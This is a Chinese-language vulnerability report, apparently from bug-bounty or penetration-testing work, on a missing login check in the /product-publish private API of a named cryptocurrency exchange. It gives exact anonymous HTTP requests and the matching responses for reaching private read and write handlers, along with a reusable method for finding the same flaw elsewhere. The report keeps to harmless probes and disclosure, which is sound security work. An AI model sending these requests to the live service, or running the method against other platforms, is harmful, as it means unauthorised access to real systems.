# Bitunix /product-publish 私有命名空间缺失登录门

## 一句话

`api.bitunix.com` 上独立部署的发布/CMS 服务 `/product-publish`，其 private 命名空间
`/product-publish/api/private/v1/publish/*` **未挂登录拦截器**：零 Token / 零 Cookie 匿名即可命中
Spring handler 并拿到 `code:"0"`；写语义 handler（标记已读）同样被匿名执行；读 handler 的 `id`
参数能穿过 DTO 抵达业务层。

## 前置条件

- `https://api.bitunix.com:443` 可达。
- **零账号 / 零 Token / 零 Cookie**。
- 本机有 TUN / fake-IP / 全局代理时：requests 设 `trust_env=False + verify=False`，curl 加 `--noproxy '*'`；
  先做负控（如 `192.0.2.123:443` 应超时），否则可能拿到代理拦截页造成假判。
- 逐发 **≥1.8s**；只打不存在的 id / 空参数，不对真实对象做写入实验。

## 基线与对照（先做，否则容易误判）

同批其它 private 服务，匿名访问其私有口正常应回登录门：

```
GET https://<同厂商其它 private 服务>/api/private/v1/<某读口>
→ 200/36B {"code":10021,"msg":"Not logged-in"}
```

若对照组出现 10021/10002、而 `/product-publish` 回 code0，即锁定「本服务漏挂登录门」，
而不是「整站都没鉴权」。

## 复现请求

公共头（实测所用；`BOX-ID` 为探测时带的头，未证明为必要条件）：

```
User-Agent: Mozilla/5.0
Accept: application/json, text/plain, */*
BOX-ID: BGion8POtestBOXid000000000000000
Origin: https://www.bitunix.com
Referer: https://www.bitunix.com/
```

### 1) 私有读 handler —— 匿名即 code0

```
GET /product-publish/api/private/v1/publish/read/hasUnread HTTP/1.1
Host: api.bitunix.com
```

判据：

```
HTTP/1.1 200
{"code":"0","msg":"result.success","data":false,"success":true}      # 63B
```

### 2) Token 校验 oracle —— 加随机 Token 逐字节同形

同 URL 追加请求头：

```
Token: 9f2c1a7b3e5d4068ab7c9d1e2f3a4b5c      # 随机 32hex
```

回包与匿名**逐字节一致**（sha16 相同）。⇒ 该 handler 连 Token 有效性校验都不触发。
（同厂商其它服务随机 Token 通常回 `code:10002`，可作反证。）

### 3) 正控 —— 有会话时走真实业务

同 URL 改带自有有效会话 Token（`useParentToken: true`）→ `{"code":"0","data":true,"success":true}`。
说明 handler 业务逻辑正常，缺的只是登录拦截器。

### 4) 写语义 handler —— 匿名执行并返回成功

```
GET /product-publish/api/private/v1/publish/read/read?publishId=999999999 HTTP/1.1
Host: api.bitunix.com
```

判据：

```
HTTP/1.1 200
{"code":"0","msg":"result.success","success":true}                  # 50B
```

注意：**真实 method 是 GET**。`POST` 同路径 + body `{"publishId":999999999}` 回
`{"code":"1","msg":"System error"}`（不绑 JSON body）。

### 5) 私有读：id 参数被消费到业务层

```
GET /product-publish/api/private/v1/publish/allAvatar?id=1        → {"code":"0","data":[],"success":true}
GET /product-publish/api/private/v1/publish/allAvatar?id=__NOTEXIST__
                                                                  → {"code":"1","msg":"System error"}
```

后者是 Integer 绑定转换失败（非 SQL 报错），证明 `id` 已进入业务层参数解析，
不是参数层直接拒绝。

### 6) 网关剥前缀确认

```
GET /publish/api/private/v1/publish/read/hasUnread
→ 404，响应体 path 回显 "/api/private/v1/publish/read/hasUnread"
```

即网关匹配 `/product-publish` 后剥掉前缀再转发；打点时务必带全前缀。

### 7) 阴性：CMS 管理写面未挂载

匿名 `OPTIONS`/`POST` 空体：

```
/product-publish/api/private/v1/publish/{create,update,list}
/product-publish/api/private/v1/publish/article/list
→ 全 404 Spring（path 保留全前缀）

/api/product/publish/test/evictAll   # 仅 OPTIONS
→ 403/2710B "Access restricted"（边缘 WAF，未发起调用）
```

结论：该基座没有挂载 CMS 内容管理写 handler，CMS 管理面应转向独立管理端，
不要在此前缀上继续猜路径。

## 判据总结（三发定生死）

| # | 请求 | 说明 |
|---|------|------|
| 1 | 匿名 `GET .../publish/read/hasUnread` | 回 `code:"0"` ⇒ 私有读口无门 |
| 2 | 同 URL + 随机 32hex Token | 与匿名**逐字节同形** ⇒ 连 Token 校验都不做 |
| 3 | 匿名 `GET .../publish/read/read?publishId=<不存在>` | 回 `code:"0"` ⇒ 写语义 handler 被匿名执行 |

补充：`allAvatar?id=1` vs `id=__NOTEXIST__` 的差异，用于证明参数落到业务层。

## 影响边界（如实）

匿名回包均为**常量 `false` / 空数组 / 对不存在 id 的成功 no-op**：
- 未取得任何用户或内容数据；
- 未观察到任何状态变更；
- 因此只主张「私有 API 缺鉴权、匿名可驱动读/写语义到业务层」，
  **不主张**数据泄露或内容篡改。

## 失败时的常见原因

- 拿到 404/502/HTML 拦截页：走了代理或出口被 WAF 挡；`--noproxy '*'` / 换出口 / 做负控。
- 回 `code:10002` / `10021`：该 handler 已补登录门（漏洞修复），或路径没带全 `/product-publish` 前缀。
- `allAvatar` 恒回参数层错误：`id` 未被消费，不是本条漏洞形态。
- 对 `create/update/list` 期待 200：该基座未挂载 CMS 管理写面，方向错。

## 复用价值

「独立部署服务的 private 命名空间漏挂登录拦截器」这一模式在交易所/白标体系里常见：
先用**同批正控**证明鉴权基线存在，再用**匿名 vs 随机 Token 回包同形**证明缺的是登录门而非
Token 校验分支，最后用**不存在 id 的写语义 no-op** 证明可达性，避免越权主张。